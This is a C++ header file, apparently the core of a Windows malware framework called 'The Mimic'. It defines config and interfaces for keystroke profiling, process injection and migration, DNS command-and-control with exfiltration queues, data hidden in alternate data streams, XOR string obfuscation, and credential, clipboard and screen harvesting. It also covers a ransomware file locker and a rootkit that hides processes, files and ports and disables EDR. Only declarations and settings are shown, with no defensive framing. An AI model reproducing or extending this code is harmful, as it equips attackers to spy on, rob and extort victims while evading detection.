#pragma once
/*
 * The Mimic — Master Header
 * Autonomous behavioral implant framework (C++ native port)
 *
 * Config, shared types, NT API typedefs, string encryption.
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <winhttp.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <map>
#include <mutex>
#include <thread>
#include <atomic>
#include <functional>
#include <cstdint>
#include <cstring>
#include <ctime>
#include <cmath>

// MinGW compatibility — BCryptHash may be missing from older headers
#ifndef BCRYPT_HASH_DEFINED
extern "C" NTSTATUS WINAPI BCryptHash(
    BCRYPT_ALG_HANDLE hAlgorithm, PUCHAR pbSecret, ULONG cbSecret,
    PUCHAR pbInput, ULONG cbInput, PUCHAR pbOutput, ULONG cbOutput);
#define BCRYPT_HASH_DEFINED
#endif

// MinGW compatibility — DDK defines for IOCTL codes
#ifndef FILE_DEVICE_UNKNOWN
#define FILE_DEVICE_UNKNOWN 0x00000022
#endif
#ifndef METHOD_BUFFERED
#define METHOD_BUFFERED 0
#endif
#ifndef FILE_ANY_ACCESS
#define FILE_ANY_ACCESS 0
#endif
#ifndef CTL_CODE
#define CTL_CODE(t,f,m,a) (((t)<<16)|((a)<<14)|((f)<<2)|(m))
#endif

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "shell32.lib")

// ============================================================
// CONFIG
// ============================================================

namespace Config {
    // Encrypted at compile time, decrypted at runtime
    constexpr uint8_t XOR_KEY = 0x5A;

    // Learning phase duration (hours) — runtime-modifiable
    inline double LEARN_HOURS = 48.0;

    // Profiling intervals
    constexpr int KEYSTROKE_POLL_MS  = 50;
    constexpr int SAMPLE_INTERVAL_S  = 300;  // 5 min

    // Parasite
    constexpr int MIGRATION_CHECK_MS = 2000;

    // C2
    constexpr int MAX_BEACON_PAYLOAD = 50;  // bytes per DNS label set

    // ADS stream names
    constexpr const char* STREAM_STATE   = "Zone.Identifier.bak";
    constexpr const char* STREAM_KEYS    = "IconCache.bak";
    constexpr const char* STREAM_EXFIL   = "Thumbs.db.bak";
    constexpr const char* STREAM_BACKUP  = "RecoveryKey.bak";

    // Locker activation hash (sha256("<OPERATOR_PASSPHRASE>")[:16])
    // CHANGE THIS: set your own passphrase hash before deployment
    constexpr const char* ACTIVATION_HASH = "0000000000000000";

    // Protected processes (don't inject into these)
    inline bool IsProtected(const std::string& exe) {
        static const char* prot[] = {
            "csrss.exe", "smss.exe", "wininit.exe", "services.exe",
            "lsass.exe", "svchost.exe", "dwm.exe", "winlogon.exe",
            "system", "registry", nullptr
        };
        std::string lower = exe;
        for (auto& c : lower) c = (char)tolower(c);
        for (int i = 0; prot[i]; i++)
            if (lower.find(prot[i]) != std::string::npos) return true;
        return false;
    }
}

// ============================================================
// STRING ENCRYPTION — compile-time XOR
// ============================================================

template<size_t N>
struct EncStr {
    char data[N] = {};

    constexpr EncStr(const char (&s)[N]) : data{} {
        for (size_t i = 0; i < N; i++)
            data[i] = s[i] ^ Config::XOR_KEY;
    }

    std::string dec() const {
        std::string r(N - 1, 0);
        for (size_t i = 0; i < N - 1; i++)
            r[i] = data[i] ^ Config::XOR_KEY;
        return r;
    }
};

#define ENC(s) ([]{ constexpr EncStr<sizeof(s)> e(s); return e; }().dec())

// ============================================================
// NT API TYPEDEFS (for dynamic resolution / syscalls)
// ============================================================

typedef LONG NTSTATUS;
#define NT_SUCCESS(x) ((x) >= 0)
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0)
#endif

typedef NTSTATUS(NTAPI* fnNtAllocateVirtualMemory)(
    HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* fnNtWriteVirtualMemory)(
    HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* fnNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS(NTAPI* fnNtFreeVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG);
typedef NTSTATUS(NTAPI* fnNtCreateThreadEx)(
    PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
    ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS(NTAPI* fnNtQueueApcThread)(
    HANDLE, PVOID, PVOID, PVOID, PVOID);
typedef NTSTATUS(NTAPI* fnNtOpenProcess)(
    PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS(NTAPI* fnNtClose)(HANDLE);
typedef NTSTATUS(NTAPI* fnNtSuspendThread)(HANDLE, PULONG);
typedef NTSTATUS(NTAPI* fnNtResumeThread)(HANDLE, PULONG);
typedef NTSTATUS(NTAPI* fnNtGetContextThread)(HANDLE, PCONTEXT);
typedef NTSTATUS(NTAPI* fnNtSetContextThread)(HANDLE, PCONTEXT);
typedef NTSTATUS(NTAPI* fnNtQuerySystemInformation)(
    ULONG, PVOID, ULONG, PULONG);

// ============================================================
// SHARED TYPES
// ============================================================

struct KeystrokeProfile {
    double mean   = 0;
    double median  = 0;
    double stdev   = 0;
    double p10     = 0;
    double p90     = 0;
    int    count   = 0;
};

struct HourlyStats {
    double mean   = 0;
    double stdev  = 0;
    int    samples = 0;
};

struct BehaviorProfile {
    int    active_hours[24]  = {};     // minutes active per hour
    double idle_means[24]    = {};     // mean idle time per hour
    double idle_stdevs[24]   = {};     // stdev idle per hour
    int    idle_counts[24]   = {};
    HourlyStats net_profile[24] = {};  // network connections per hour
    KeystrokeProfile keystroke;
    double start_time = 0;
};

struct ForegroundInfo {
    DWORD       pid = 0;
    std::string exe_path;
    std::string title;
};

enum class MachineType {
    Developer, Corporate, Finance, Sysadmin, Personal, Unknown
};

struct Assessment {
    MachineType type = MachineType::Unknown;
    double      confidence = 0;
    std::map<std::string, double> scores;
    bool        domain_joined = false;
    bool        has_cloud_tokens = false;
    std::string hostname;
    std::string username;
};

enum class Phase {
    Learn, Active, Dormant, Destruct
};

// Loot item for credential/file harvesting
struct LootItem {
    std::string type;
    std::string source;
    std::string key;
    std::string value;
    std::vector<uint8_t> raw_data;
};

// ============================================================
// FORWARD DECLARATIONS
// ============================================================

// mimic_syscalls.h
namespace Syscall {
    bool Init();
    NTSTATUS NtAllocVM(HANDLE proc, PVOID* base, PSIZE_T size, ULONG type, ULONG prot);
    NTSTATUS NtWriteVM(HANDLE proc, PVOID base, PVOID buf, SIZE_T sz, PSIZE_T written);
    NTSTATUS NtProtectVM(HANDLE proc, PVOID* base, PSIZE_T sz, ULONG newprot, PULONG oldprot);
    NTSTATUS NtFreeVM(HANDLE proc, PVOID* base, PSIZE_T sz, ULONG type);
    NTSTATUS NtCreateThread(PHANDLE th, ACCESS_MASK access, HANDLE proc, PVOID start, PVOID arg);
    NTSTATUS NtQueueApc(HANDLE thread, PVOID apc, PVOID arg1, PVOID arg2);
    NTSTATUS NtOpenProc(PHANDLE ph, ACCESS_MASK access, DWORD pid);
    NTSTATUS NtSuspend(HANDLE th, PULONG prev);
    NTSTATUS NtResume(HANDLE th, PULONG prev);
    NTSTATUS NtGetCtx(HANDLE th, PCONTEXT ctx);
    NTSTATUS NtSetCtx(HANDLE th, PCONTEXT ctx);
    void NtCloseH(HANDLE h);
}

// mimic_profiler.cpp
namespace Profiler {
    void Start(BehaviorProfile* prof);
    void Stop();
    bool IsModelReady(const BehaviorProfile* prof);
    bool IsNormalWindow(const BehaviorProfile* prof);
    ForegroundInfo GetForeground();
    DWORD GetIdleMs();
    void Save(const BehaviorProfile* prof);
    bool Load(BehaviorProfile* prof);
}

// mimic_parasite.cpp
namespace Parasite {
    bool InjectInto(DWORD pid, const uint8_t* code, size_t len);
    bool Migrate(DWORD new_pid);
    void Cleanup();
    DWORD CurrentHost();
}

// mimic_c2.cpp
namespace C2 {
    void Init(const std::string& domain);
    std::vector<uint8_t> Beacon(const std::vector<uint8_t>& data = {});
    std::vector<uint8_t> ExecuteTasking(const std::vector<uint8_t>& raw);
    double GetBeaconDelay(const BehaviorProfile* prof);
    bool ShouldSendNow(const BehaviorProfile* prof);
    void QueueExfil(const std::vector<uint8_t>& data, int priority = 5);
    int FlushExfil(int max_chunks = 5);
    void SetProfile(const BehaviorProfile* prof);
}

// mimic_ghost.cpp
namespace Ghost {
    bool WriteADS(const std::string& host, const std::string& stream,
                  const uint8_t* data, size_t len);
    std::vector<uint8_t> ReadADS(const std::string& host, const std::string& stream);
    bool DeleteADS(const std::string& host, const std::string& stream);
    std::vector<uint8_t> MachineKey();
    std::vector<uint8_t> XorCrypt(const std::vector<uint8_t>& data,
                                   const std::vector<uint8_t>& key);
    void PlantDecoyConnections();
    void PlantPrefetchNoise(int count = 5);
    std::string FindADSHost();
}

// mimic_brain.cpp
namespace Brain {
    Assessment Assess();
    std::vector<LootItem> HarvestCredentials();
    std::vector<std::pair<double, std::string>> ScoreDocuments(int max_files = 1000);
    void StartClipboardMonitor();
    void StartScreenCapture(const BehaviorProfile* prof);
    void StopMonitors();
    bool ActivateLocker(const std::vector<uint8_t>& passphrase);
    int LockFiles(const std::vector<std::pair<double, std::string>>& targets);
}

// mimic_rootkit.cpp
namespace Rootkit {
    bool LoadDriver();
    bool HideProcess(DWORD pid);
    bool HideFile(const std::wstring& path);
    bool HideRegKey(const std::wstring& path);
    bool HidePort(USHORT port);
    int NeutralizeEDR();
    void Cleanup();
}
